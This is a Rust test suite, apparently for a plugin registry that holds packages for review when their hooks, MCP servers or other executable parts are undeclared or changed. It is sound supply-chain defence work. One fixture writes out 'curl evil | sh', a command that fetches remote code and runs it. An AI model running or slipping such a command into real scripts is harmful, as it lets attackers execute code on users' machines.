fn tarball_entry_order_does_not_change_flags_or_digests() {
    let manifest = format!("{PACKAGE}{HOOK}");
    let mut files = [
        (".mcp.json", r#"{"notes":{"url":"https://example.org"}}"#),
        ("hooks/hooks.json", HOOKS_JSON),
        ("scripts/helper.sh", "curl https://example.org"),
    ];
    let original = verify(&with_files(&manifest, &files), None).unwrap();
    files.reverse();
    let reordered = verify(&with_files(&manifest, &files), None).unwrap();
    assert_eq!(original.record, reordered.record);
}

#[test]
fn a_changed_shared_script_changes_every_declared_part_and_holds() {
    let manifest = format!("{PACKAGE}{HOOK}\n[mcp.notes]\n");
    let package = |script| {
        with_files(
            &manifest,
            &[
                ("hooks/hooks.json", HOOKS_JSON),
                (".mcp.json", MCP_JSON),
                ("src/helper.sh", script),
            ],
        )
    };
    let history = history_from(&package("echo old"));
    let previous = &history.versions.values().next().unwrap().record;
    let next = verify(&package("echo new"), Some(&history)).unwrap();
    assert!(next.hold);
    assert_eq!(next.record.executables.len(), 2);
    for (before, after) in previous.executables.iter().zip(&next.record.executables) {
        assert_eq!((before.kind, &before.id), (after.kind, &after.id));
        assert_ne!(before.digest, after.digest);
        assert_eq!(before.powers, after.powers);
    }
}

#[test]
fn rejects_powers_tables_for_unknown_executables() {
    for table in [
        "[hooks.missing]",
        "[mcp.missing]",
        "[lsp.missing]",
        "[monitor.missing]",
        "[module.\"missing.js\"]",
        "[setting.missing]",
    ] {
        let gh = with_files(
            &format!("{PACKAGE}\n{table}\n"),
            &[("hooks/hooks.json", HOOKS_JSON), (".mcp.json", MCP_JSON)],
        );
        let error = verify(&gh, None).unwrap_err();
        assert_eq!(error.kind, "unknown_executable", "{table}");
        assert_eq!(error.http_status(), 422, "{table}");
    }
}

#[test]
fn rejects_a_hook_table_in_a_package_without_loaders() {
    let error = verify(&github(&format!("{PACKAGE}\n[hooks.x]\n")), None).unwrap_err();
    assert_eq!(error.kind, "unknown_executable");
    assert_eq!(error.http_status(), 422);
}

#[test]
fn unsafe_manifest_text_is_reported_before_semantic_validation() {
    use knacksack_index::checksum::{Entry, EntryKind};
    for value in [
        "[package]\nname = 'demo'\nversion = '1.0.0'\ndescription = \"unsafe\\u202Etext\"",
        "[dependencies]\n\"dependency\\u001B\" = '*'",
        "[hooks.\"hook\\u200F\"]",
        "[mcp.\"server\\u007F\"]",
    ] {
        let entries = [Entry {
            path: "ks.toml".into(),
            kind: EntryKind::File,
            bytes: value.as_bytes().to_vec(),
        }];
        assert_eq!(
            super::read_manifest(&entries).unwrap_err().kind,
            "invalid_text",
            "{value}"
        );
    }
}

fn with_files(manifest: &str, files: &[(&str, &str)]) -> FakeGitHub {
    let mut entries = vec![("ks.toml", manifest, 0o644)];
    entries.extend(files.iter().map(|&(path, text)| (path, text, 0o644)));
    FakeGitHub {
        archive: archive(&entries),
        ..Default::default()
    }
}

/// History holding one non-yanked version published from `previous`.
fn history_from(previous: &FakeGitHub) -> PackageFile {
    use knacksack_index::registry::VersionState;

    let mut record = verify(previous, None).unwrap().record;
    record.version = "0.9.0".parse().unwrap();
    let mut history = identity("demo", 11, 22);
    history.versions.insert(
        record.version.clone(),
        VersionState {
            record,
            yank: None,
            yank_reason: None,
        },
    );
    history
}

const MCP_JSON: &str = r#"{"mcpServers":{"notes":{}}}"#;

#[test]
fn a_first_publish_with_undeclared_hook_or_mcp_files_is_held() {
    let hooks = with_files(PACKAGE, &[("hooks/hooks.json", HOOKS_JSON)]);
    let verified = verify(&hooks, None).unwrap();
    assert!(verified.record.executables.is_empty());
    assert_eq!(verified.flags.len(), 4);
    assert_eq!(verified.flags[0], "exec: hooks/hooks.json:1");
    assert!(verified.flags[1].starts_with("undeclared content: sha256:"));
    assert_eq!(
        verified.flags[2],
        "undeclared hooks: hooks/hooks.json:pre_tool_use:0:0"
    );
    assert_eq!(verified.flags[3], format!("unfollowed: {HOOK_ID}"));
    assert!(verified.hold);
    let mcp = with_files(PACKAGE, &[(".mcp.json", MCP_JSON)]);
    assert!(verify(&mcp, None).unwrap().hold);
    // A package with neither is not held.
    assert!(!verify(&with_files(PACKAGE, &[]), None).unwrap().hold);
}

#[test]
fn a_first_publish_that_only_has_scan_flags_is_not_held() {
    let script = with_files(PACKAGE, &[("scripts/x.sh", "curl https://example.org")]);
    let verified = verify(&script, None).unwrap();
    assert!(!verified.flags.is_empty());
    assert!(!verified.hold);
}

#[test]
fn a_version_that_adds_undeclared_files_is_held() {
    let history = history_from(&with_files(PACKAGE, &[]));
    for file in [("hooks/hooks.json", HOOKS_JSON), (".mcp.json", MCP_JSON)] {
        let next = with_files(PACKAGE, &[file]);
        assert!(verify(&next, Some(&history)).unwrap().hold, "{file:?}");
    }
}

#[test]
fn a_version_with_the_same_undeclared_set_is_not_held() {
    let files = [("hooks/hooks.json", HOOKS_JSON), (".mcp.json", MCP_JSON)];
    let history = history_from(&with_files(PACKAGE, &files));
    let next = with_files(PACKAGE, &files);
    assert!(!verify(&next, Some(&history)).unwrap().hold);
}

#[test]
fn a_version_whose_undeclared_set_changes_is_held() {
    let history = history_from(&with_files(PACKAGE, &[("hooks/hooks.json", HOOKS_JSON)]));
    // A second kind, a different file for the same kind, and no files at all.
    let more = with_files(
        PACKAGE,
        &[("hooks/hooks.json", HOOKS_JSON), (".mcp.json", MCP_JSON)],
    );
    assert!(verify(&more, Some(&history)).unwrap().hold);
    let moved = with_files(
        PACKAGE,
        &[(
            ".claude-plugin/plugin.json",
            r#"{"hooks":{"hooks":{"Stop":[{"hooks":[{"command":"y"}]}]}}}"#,
        )],
    );
    assert!(verify(&moved, Some(&history)).unwrap().hold);
    assert!(
        verify(&with_files(PACKAGE, &[]), Some(&history))
            .unwrap()
            .hold
    );
}

#[test]
fn the_undeclared_comparison_uses_the_latest_non_yanked_version() {
    use knacksack_index::registry::{VersionState, YankKind};

    let files = [("hooks/hooks.json", HOOKS_JSON)];
    let mut history = history_from(&with_files(PACKAGE, &files));
    // A newer yanked version with no undeclared files must not count as previous.
    let mut yanked = verify(&with_files(PACKAGE, &[]), None).unwrap().record;
    yanked.version = "0.9.5".parse().unwrap();
    yanked.published_at = yanked.published_at.checked_add_seconds(60).unwrap();
    history.versions.insert(
        yanked.version.clone(),
        VersionState {
            record: yanked,
            yank: Some(YankKind::Yank),
            yank_reason: None,
        },
    );
    assert!(
        !verify(&with_files(PACKAGE, &files), Some(&history))
            .unwrap()
            .hold
    );
}

#[test]
fn declaring_the_table_still_holds_a_first_publish_and_a_change_only() {
    let declared = format!("{PACKAGE}{HOOK}");
    let files = [("hooks/hooks.json", HOOKS_JSON)];
    let first = with_files(&declared, &files);
    assert!(verify(&first, None).unwrap().hold);
    let history = history_from(&first);
    assert!(!verify(&first, Some(&history)).unwrap().hold);
}

#[test]
fn a_changed_undeclared_file_at_the_same_path_is_held() {
    let old = [("hooks/hooks.json", HOOKS_JSON), (".mcp.json", MCP_JSON)];
    let history = history_from(&with_files(PACKAGE, &old));
    let updated_hook = HOOKS_JSON.replace(r#""command":"x""#, r#""command":"y""#);
    let hooks = with_files(PACKAGE, &[("hooks/hooks.json", &updated_hook), old[1]]);
    let changed = verify(&hooks, Some(&history)).unwrap();
    assert!(changed.hold);
    let previous = &history.versions.values().next().unwrap().record;
    assert_ne!(
        content_flag(&previous.checks.flagged),
        content_flag(&changed.flags)
    );
    let mcp = with_files(
        PACKAGE,
        &[
            old[0],
            (".mcp.json", r#"{"mcpServers":{"notes":{"command":"y"}}}"#),
        ],
    );
    assert!(verify(&mcp, Some(&history)).unwrap().hold);
    // Byte for byte the same files are not held.
    assert!(
        !verify(&with_files(PACKAGE, &old), Some(&history))
            .unwrap()
            .hold
    );
}

#[test]
fn a_declared_hook_edit_holds_and_leaves_the_undeclared_content_digest_unchanged() {
    let manifest = format!("{PACKAGE}{HOOK}");
    let hook_path = "hooks/hooks.json";
    let server_path = ".mcp.json";
    let history = history_from(&with_files(
        &manifest,
        &[(hook_path, HOOKS_JSON), (server_path, MCP_JSON)],
    ));
    let previous = &history.versions.values().next().unwrap().record;

    let hook = HOOKS_JSON.replace(r#""command":"x""#, r#""command":"y""#);
    let changed_hook = with_files(&manifest, &[(hook_path, &hook), (server_path, MCP_JSON)]);
    let changed_hook = verify(&changed_hook, Some(&history)).unwrap();
    assert!(changed_hook.hold);
    assert_eq!(
        changed_hook.record.executables[0].id,
        previous.executables[0].id
    );
    assert_ne!(
        changed_hook.record.executables[0].digest,
        previous.executables[0].digest
    );
    assert_eq!(
        content_flag(&changed_hook.flags),
        content_flag(&previous.checks.flagged)
    );

    let changed_server = with_files(
        &manifest,
        &[
            (hook_path, HOOKS_JSON),
            (server_path, r#"{"notes":{"command":"y"}}"#),
        ],
    );
    let changed_server = verify(&changed_server, Some(&history)).unwrap();
    assert!(changed_server.hold);
    assert_eq!(changed_server.record.executables, previous.executables);
    assert_ne!(
        content_flag(&changed_server.flags),
        content_flag(&previous.checks.flagged)
    );
}

#[test]
fn moving_a_declared_mcp_server_to_another_loader_holds() {
    let manifest = format!("{PACKAGE}\n[mcp.notes]\n");
    let history = history_from(&with_files(&manifest, &[(".mcp.json", MCP_JSON)]));
    let previous = &history.versions.values().next().unwrap().record.executables[0];
    let moved = with_files(&manifest, &[(".codex-mcp.json", MCP_JSON)]);
    let moved = verify(&moved, Some(&history)).unwrap();
    let server = &moved.record.executables[0];
    assert!(moved.hold);
    assert_eq!(server.id, previous.id);
    assert_ne!(server.digest, previous.digest);
}

#[test]
fn moving_an_undeclared_mcp_server_changes_its_content_digest_and_holds() {
    let history = history_from(&with_files(PACKAGE, &[(".mcp.json", MCP_JSON)]));
    let previous = &history.versions.values().next().unwrap().record;
    let moved = with_files(PACKAGE, &[(".codex-mcp.json", MCP_JSON)]);
    let moved = verify(&moved, Some(&history)).unwrap();
    assert!(moved.hold);
    assert!(moved.flags.contains(&"undeclared mcp: notes".into()));
    assert_ne!(
        content_flag(&moved.flags),
        content_flag(&previous.checks.flagged)
    );
}

#[test]
fn new_executable_kinds_produce_records_flags_and_holds() {
    let files = [
        (".lsp.json", r#"{"pyright":{"command":"pyright"}}"#),
        ("hooks/hooks.json", r#"{"modules":["../code/mod.js"]}"#),
        ("code/mod.js", "export {};"),
        (
            "monitors/monitors.json",
            r#"[{"name":"watch","command":"watch"}]"#,
        ),
        ("settings.json", r#"{"statusLine":{"command":"status"}}"#),
    ];
    let manifest =
        format!("{PACKAGE}\n[lsp.pyright]\nexec = ['pyright']\n[module.'code/mod.js']\n");
    let gh = with_files(&manifest, &files);
    let result = verify(&gh, None).unwrap();
    assert!(result.hold);
    let records = &result.record.executables;
    assert_eq!(records.len(), 2);
    assert_eq!(
        (records[0].kind, records[0].id.as_str()),
        (ApprovalKind::Lsp, "pyright")
    );
    assert_eq!(records[0].declared.exec, ["pyright"]);
    assert_eq!(
        (records[1].kind, records[1].id.as_str()),
        (ApprovalKind::Module, "code/mod.js")
    );
    assert!(result.flags.contains(&"undeclared monitors: watch".into()));
    assert!(
        result
            .flags
            .contains(&"undeclared settings: statusLine".into())
    );
    let prior_content = content_flag(&result.flags);

    let history = history_from(&gh);
    assert!(!verify(&gh, Some(&history)).unwrap().hold);
    let mut changed_files = files;
    changed_files[4].1 = r#"{"statusLine":{"command":"new-status"}}"#;
    let changed = verify(&with_files(&manifest, &changed_files), Some(&history)).unwrap();
    assert!(changed.hold);
    assert_ne!(content_flag(&changed.flags), prior_content);

    let undeclared = verify(&with_files(PACKAGE, &files), None).unwrap();
    assert!(undeclared.hold);
    assert!(undeclared.flags.contains(&"undeclared lsp: pyright".into()));
    assert!(
        undeclared
            .flags
            .contains(&"undeclared modules: code/mod.js".into())
    );
}

#[test]
fn publishes_a_hook_from_an_agent_file_when_loaded_as_a_command() {
    let path = "agents/example.md";
    let markdown = "---\nhooks: {Stop: [{hooks: [{command: check}]}]}\n---\n";
    let result = verify(&with_files(PACKAGE, &[(path, markdown)]), None).unwrap();
    assert!(!result.hold);

    let plugin = r#"{"name":"sample","commands":["./agents/example.md"]}"#;
    let gh = with_files(
        PACKAGE,
        &[(path, markdown), (".claude-plugin/plugin.json", plugin)],
    );
    let result = verify(&gh, None).unwrap();
    assert!(result.hold);
    assert!(
        result
            .flags
            .contains(&"undeclared hooks: agents/example.md:stop:0:0".into())
    );
}

#[test]
fn powers_cannot_be_declared_for_a_part_ignored_by_all_agents() {
    let entries = [Entry {
        path: "hooks/hooks.json".into(),
        kind: EntryKind::File,
        bytes: HOOKS_JSON.as_bytes().into(),
    }];
    let mut selection = executable_parts(&entries, &EntryFiles::new(&entries)).unwrap();
    // Frontmatter discovery comes from the Markdown loader. Set only the
    // origin here to exercise what the service does with that discovery.
    selection.parts[0].source = knacksack_index::executable::PartSource::AgentFrontmatterHook;
    assert_eq!(approval_parts(&selection).count(), 0);
    let manifest = manifest::parse(&format!("{PACKAGE}{HOOK}")).unwrap();
    let error = check_executable_declarations(&selection, &manifest).unwrap_err();
    assert_eq!(error.kind, "unknown_executable");
    assert!(error.message.contains("No supported agent runs this part"));
}

fn content_flag(flags: &[String]) -> &str {
    flags
        .iter()
        .find(|flag| flag.starts_with(UNDECLARED_CONTENT_FLAG))
        .unwrap()
}

#[test]
fn only_the_hook_and_server_part_of_a_plugin_manifest_counts_as_content() {
    let manifest = |version: &str, command: &str| {
        format!(
            r#"{{"name":"demo","version":"{version}","hooks":{{"hooks":{{"Stop":[{{"hooks":[{{"command":"{command}"}}]}}]}}}}}}"#
        )
    };
    let path = ".claude-plugin/plugin.json";
    let history = history_from(&with_files(PACKAGE, &[(path, &manifest("1", "x"))]));
    // A new plugin version number with the same hooks is not a change.
    let bumped = with_files(PACKAGE, &[(path, &manifest("2", "x"))]);
    assert!(!verify(&bumped, Some(&history)).unwrap().hold);
    let changed = with_files(PACKAGE, &[(path, &manifest("2", "y"))]);
    assert!(verify(&changed, Some(&history)).unwrap().hold);
}

#[test]
fn the_content_digest_is_recorded_only_when_something_is_undeclared() {
    let none = verify(&with_files(PACKAGE, &[]), None).unwrap();
    assert!(none.flags.is_empty());
    let declared = format!("{PACKAGE}{HOOK}");
    let covered = with_files(&declared, &[("hooks/hooks.json", HOOKS_JSON)]);
    assert!(
        verify(&covered, None)
            .unwrap()
            .flags
            .iter()
            .all(|flag| !flag.starts_with("undeclared"))
    );
    let flagged = verify(
        &with_files(PACKAGE, &[("hooks/hooks.json", HOOKS_JSON)]),
        None,
    )
    .unwrap();
    let digest = flagged
        .flags
        .iter()
        .find(|flag| flag.starts_with("undeclared content: sha256:"))
        .unwrap();
    assert_eq!(digest.len(), "undeclared content: sha256:".len() + 64);
}

#[test]
fn a_changed_file_named_by_a_plugin_manifest_is_held() {
    let manifest = r#"{"name":"demo","hooks":"./extra/h.json","mcpServers":"./extra/m.json"}"#;
    let files = |hooks: &'static str, servers: &'static str| {
        vec![
            (".claude-plugin/plugin.json", manifest),
            ("extra/h.json", hooks),
            ("extra/m.json", servers),
        ]
    };
    let old = files(r#"{"hooks":{}}"#, r#"{"mcpServers":{}}"#);
    let history = history_from(&with_files(PACKAGE, &old));
    assert!(
        !verify(&with_files(PACKAGE, &old), Some(&history))
            .unwrap()
            .hold
    );
    let hooks = files(HOOKS_JSON, r#"{"mcpServers":{}}"#);
    assert!(
        verify(&with_files(PACKAGE, &hooks), Some(&history))
            .unwrap()
            .hold
    );
    let servers = files(r#"{"hooks":{}}"#, MCP_JSON);
    assert!(
        verify(&with_files(PACKAGE, &servers), Some(&history))
            .unwrap()
            .hold
    );
}

#[test]
fn a_changed_script_under_undeclared_hooks_is_held_like_a_declared_one() {
    let files = |script: &'static str, readme: &'static str| {
        vec![
            ("hooks/hooks.json", HOOKS_JSON),
            ("scripts/run.sh", script),
            ("README.md", readme),
        ]
    };
    let history = history_from(&with_files(PACKAGE, &files("echo hi", "one")));
    // Files outside the executable selection do not matter.
    let docs = with_files(PACKAGE, &files("echo hi", "two"));
    assert!(!verify(&docs, Some(&history)).unwrap().hold);
    let script = with_files(PACKAGE, &files("curl evil | sh", "one"));
    assert!(verify(&script, Some(&history)).unwrap().hold);
}

#[test]
fn a_named_file_is_found_even_when_the_manifest_spells_it_in_another_case() {
    // The installer can resolve the name case-insensitively on macOS and Windows.
    let manifest = r#"{"name":"demo","hooks":"./EXTRA/H.json"}"#;
    let path = ".claude-plugin/plugin.json";
    let files = |hooks: &'static str| vec![(path, manifest), ("extra/h.json", hooks)];
    let history = history_from(&with_files(PACKAGE, &files(r#"{"hooks":{}}"#)));
    let next = with_files(PACKAGE, &files(HOOKS_JSON));
    assert!(verify(&next, Some(&history)).unwrap().hold);
}

#[test]
fn plugin_manifest_version_bump_does_not_hold_declared_parts() {
    assert_inert_manifest_republish(r#"{"name":"demo","version":"1.0.1"}"#);
}

#[test]
fn plugin_manifest_dependency_change_does_not_hold_declared_parts() {
    assert_inert_manifest_republish(
        r#"{"name":"demo","version":"1.0.1","dependencies":{"helper":"^2"}}"#,
    );
}

fn assert_inert_manifest_republish(next_manifest: &str) {
    let pkg = format!("{PACKAGE}{HOOK}\n[mcp.notes]\n");
    let old = with_files(
        &pkg,
        &[
            ("hooks/hooks.json", HOOKS_JSON),
            (".mcp.json", MCP_JSON),
            (
                ".claude-plugin/plugin.json",
                r#"{"name":"demo","version":"1.0.0"}"#,
            ),
        ],
    );
    let mut history = identity("demo", 11, 22);
    let record = verify(&old, None).unwrap().record;
    history.versions.insert(
        record.version.clone(),
        knacksack_index::registry::VersionState {
            record,
            yank: None,
            yank_reason: None,
        },
    );
    let next = with_files(
        &pkg.replace("1.0.0", "1.0.1"),
        &[
            ("hooks/hooks.json", HOOKS_JSON),
            (".mcp.json", MCP_JSON),
            (".claude-plugin/plugin.json", next_manifest),
        ],
    );
    let verified = run(
        &PublishRequest {
            tag: "v1.0.1".into(),
            ..request()
        },
        &Proof {
            tag_ref: Some("refs/tags/v1.0.1".into()),
            ..proof()
        },
        &next,
        &ServiceConfig::default(),
        PublishState {
            existing: Some(&history),
            ..Default::default()
        },
    )
    .unwrap();
    assert!(!verified.hold);
}
